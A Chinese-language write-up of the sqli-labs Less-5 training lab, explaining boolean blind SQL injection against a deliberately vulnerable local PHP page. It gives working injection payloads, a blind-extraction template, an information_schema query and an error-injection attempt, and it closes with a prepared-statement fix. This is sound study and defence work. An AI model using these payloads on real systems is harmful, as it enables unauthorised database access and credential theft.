# sqli-labs Less-5 Writeup

- 日期：2026-12-20
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：字符型布尔盲注（页面无列回显）
- 状态：已完成

## 1. 一句话结论

这关页面不再回显查询到的列，只通过 `You are in...........` 的有无告诉你“查到行没有”：有结果就显示这句话，无结果就空白（语法错误则 500 断页）。联合查询看不到数据，只能把每个字符写成真/假条件，靠布尔盲注逐位问出来。

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-5/?id=____`

关键代码：

```php
16  error_reporting(0);
20  $id=$_GET['id'];
29  $sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
30  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
31  $row = mysqli_fetch_array($result);
33  if($row) {
36      echo 'You are in...........';
40  } else {
44      print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
```

我的理解：

- 第 30、31 行执行 SQL 并取一行，第 33 行 `if($row)` 只判断“有没有查到行”：有就执行第 36 行 `echo 'You are in...........'`——注意**只 echo 这句固定文字，不再像 Less-1 那样 echo `$row['username']` 和 `$row['password']`**；没有就进入 else 分支什么都不显示。查询结果其实还在，只是页面不打印，所以只剩“有行 / 无行”两种状态，只能靠问真假来取数据，这就是盲注。

报错分支说明：`print_r(mysqli_error(...))` 在这里**看不到任何报错内容**，原因和前几关一样——第 16 行 `error_reporting(0)` 关掉了显示，同时 PHP 8.4 里 `mysqli_query` 出错默认抛 `mysqli_sql_exception` 异常，脚本直接 500 中止，第 44 行走不到。页面标题里的 “Double Query”（双查询/报错注入）在本环境打不通，详见第 4 节第 6 问。

## 3. 复现步骤

> 「参数」列只写 `id=` 后面的内容，方便别人复现。页面的两种空白要分清：**500 断页** = 只有 Welcome、底部图片没出来；**200 空白** = 完整页面但中间没有 `You are in`。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | You are in........... | 页面能正常访问；有结果时只输出固定句子，不回显列数据 |
| 2 | 加单引号 | `1'` | 500 断页（只有 Welcome） | 单引号提前结束字符串，尾巴 `' LIMIT 0,1` 没有配对引号，语法错误，mysqli 抛异常 500 中断 |
| 3 | 闭合注释 | `1' --+` | You are in........... | `'` 闭合字符串、`--+` 注释掉尾巴，语法恢复 → 本关闭合方式就是 `'`，与 Less-1 相同 |
| 4 | 恒真条件 | `1' and 1=1 --+` | You are in........... | 条件恒真，`id='1'` 那一行照常返回 → 有行 → You are in |
| 5 | 恒假条件 | `1' and 1=2 --+` | 200 空白 | 条件恒假，WHERE 不成立返回 0 行 → 完整空白页；和真条件形成对比，注入可判断真假 |
| 6 | 猜库名首字母（对） | `1' and substr(database(),1,1)='s' --+` | You are in........... | `substr(database(),1,1)` 取库名第 1 个字符 `s`，比较为真 → 有行，泄露库名首字母 |
| 7 | 猜库名首字母（错） | `1' and substr(database(),1,1)='x' --+` | 200 空白 | 比较为假 → 0 行 → 空白；真/假页面不同，说明可以逐位猜数据 |
| 8 | 猜库名长度 | `1' and length(database())=8 --+` | You are in........... | 库名长度为 8，给脚本逐位猜确定要问几位 |
| 9 | 尝试报错注入 | `1' and updatexml(1,concat(0x7e,database()),1) --+` | 500 断页 | 故意触发 XPath 报错，但 mysqli 抛异常 + error_reporting(0)，报错文本没输出 → 本环境报错注入不可用 |
| 10 | 脚本跑库名 | 见附录脚本 | `security` | 脚本按“长度 + ASCII 二分”逐位问出当前库名 |
| 11 | 脚本跑表名 | 见附录脚本 | `emails,uagents,referers,users` | 用子查询问出 `security` 库的 4 张表 |
| 12 | 脚本跑列名 | 见附录脚本 | `id,username,password` | 问出 `users` 表的 3 列 |
| 13 | 脚本拖账号密码 | 见附录脚本 | 13 组 `用户名:密码` | 问出 13 组账号密码，与 Less-1 联合查询结果一致 |

## 4. 原理解释（不看笔记，用自己的话答）

1. 这关的查询结果为什么不显示了？前几关的联合查询回显法为什么在这里用不了？
   答：第 36 行只 echo 固定文本 `You are in...........`，不再 echo `$row['username']` / `$row['password']`，查询结果虽然还在但页面不打印，所以只剩“有没有行”两种状态。联合查询虽然能把数据拼进结果行里，但页面只判断有没有行、不输出列的内容，最多让 `You are in` 出现或不出现，拿不到具体数据。
2. `and 1=1` 和 `and 1=2` 分别让数据库返回几行？页面靠什么区分“真”和“假”？
   答：一行，零行。`and 1=1` 为真返回 `id='1'` 那一行；`and 1=2` 为假返回 0 行。页面靠 `You are in...........` 是否出现区分真和假。
3. `substr(database(),1,1)='s'` 每一段是什么意思？`length(database())=8` 又是干什么用的？
   答：`database()` 取当前库名 `security`；`substr(database(),1,1)` 取库名第 1 个字符（从 1 开始数），结果是 `s`，再和 `'s'` 比较，相等为真、不等为假。整句是两个条件用 `and` 连起来，都为真页面才有 `You are in`，否则空白。`length(database())=8` 是问库名一共有几个字符，`security` 长度是 8 所以为真；脚本靠它先确定要猜多少位，才能逐位问完整个库名。
4. 为什么 `1'` 是 500 断页，而 `and 1=2` 是 200 完整空白？两种“空白”在页面上怎么一眼区分？
   答：因为前者是语法错误（mysqli 抛异常、PHP 500 中断，页面只输出到 Welcome，底部图片没有）；后者 SQL 合法，只是 `and 1=2` 让条件不成立、返回 0 行（200 完整页面，底部图片正常，只是中间没有 `You are in`）。一眼区分：500 断页缺底部图片，200 空白页结构完整。
5. 手工逐位猜要上千次请求，脚本怎么代替你？用 ASCII 二分（`ascii(substr(...))>mid`）为什么能把每个字符的猜测次数压到 7 次左右？
   答：脚本自动把每一位写成 `ascii(substr((表达式),位,1))>mid` 拼进 payload 发请求，页面有 `You are in` 说明大于 mid、空白说明不大于，二分缩范围直到锁定 ASCII 码。可打印 ASCII 共 95 个，2 的 7 次方为 128，足够覆盖，所以每个字符最多 7 次；先 `length()` 二分问出总长度，再逐位循环就拼出整串。
6. `updatexml` / `extractvalue` 的报错注入为什么打不通？和 Less-2、Less-3、Less-4 看不到报错是同一回事吗？
   答：报错注入的原理是把 `database()` 拼进 `concat(0x7e, ...)`（`0x7e` 是 `~`），再交给 `updatexml` 当 XPath 表达式，故意让 MySQL 报 `XPATH syntax error: '~security'`，借错误消息带出数据；`extractvalue` 同理。`error_reporting(0)` 关了显示，更重要的是 PHP 8.4 的 mysqli 默认出错就抛 `mysqli_sql_exception`，脚本没有 catch，在第 30 行直接异常终止成 500 断页，第 44 行 `print_r(mysqli_error())` 根本走不到，报错文本只存在于异常里、没输出到页面。
   和 Less-2、Less-3、Less-4 是同一个根本原因（mysqli 抛异常 + 页面不显示报错），但影响不一样：前几关只要联合查询能用，不需要报错；Less-5 是盲注关，报错注入本是它的常规捷径，被同一个原因堵死后只能走布尔盲注。
7. 这一关的漏洞根因和修复方法，和 Less-1 有区别吗？
   答：没有区别。根因同样是第 29 行把 `$id` 直接拼进 `WHERE id='$id'` 的字符串位置交给数据库执行；只是这关不回显列，利用方式从联合查询变成布尔盲注，修复同样是 `WHERE id = ?` 预处理（`?` 不加引号）。

## 5. 漏洞根因与修复

- 根因（一句话）：第 29 行 `$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";` 把 URL 里的 `id` 原样拼进 SQL 文本，补 `'` 闭合、`--+` 注释尾巴后，`and`、`substr()` 等都能被当成 SQL 语法执行；页面虽不回显列，但“有无结果”仍受输入控制，可被逐位问出数据。
- 修复：与 Less-1 完全相同，`WHERE id = ?` 预处理即可，`?` 外面不加引号。

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'You are in...........';
} else {
    echo '用户不存在';
}
```

- 预处理能否防住盲注：可以。盲注同样依赖注入串改变 WHERE 条件，预处理后 `?` 只接收一个值，输入里的 `and`、`substr()` 只是被当作 id 值参与比较，查不到对应行，页面状态不再受控制。

## 6. 收获与遗留问题

- 收获：理解了盲注：页面不回显列时，靠 `You are in` 的有无区分真假，把数据写成 `and substr(...)=...` 的条件逐位问出；分清 500 断页空白和 200 无结果空白；用 Python 脚本 + ASCII 二分自动取数，2 秒拖出全表。
- 回看：4-6 报错注入为什么打不通（PHP 8.4 的 mysqli 默认抛异常导致 500、第 44 行 `print_r` 走不到）还要再消化。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-5/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 正常 / 闭合 | `1` / `1' --+` |
| 恒真 / 恒假 | `1' and 1=1 --+` / `1' and 1=2 --+` |
| 猜库名第 1 个字符 | `1' and substr(database(),1,1)='s' --+` |
| 猜库名长度 | `1' and length(database())=8 --+` |
| 盲注模板 | `1' and ascii(substr((<表达式>),<第几位>,1))><ASCII 中间值> --+` |
| 页面判据 | 有 `You are in...........` = 真；200 完整空白 = 假；500 断页 = 语法错 |
| 脚本取数 | `python3 Less-5-blind.py` |

要点备忘：
- 闭合方式：`'` + `--+`（模板 `id='$id'`，与 Less-1 相同）
- 本关特点：页面只回显真假，不回显列 → 布尔盲注
- 表达式：`database()`、`(select group_concat(table_name) from information_schema.tables where table_schema=database())` 等
- 报错注入不可用：`updatexml` / `extractvalue` 触发 500，看不到 XPATH 报错
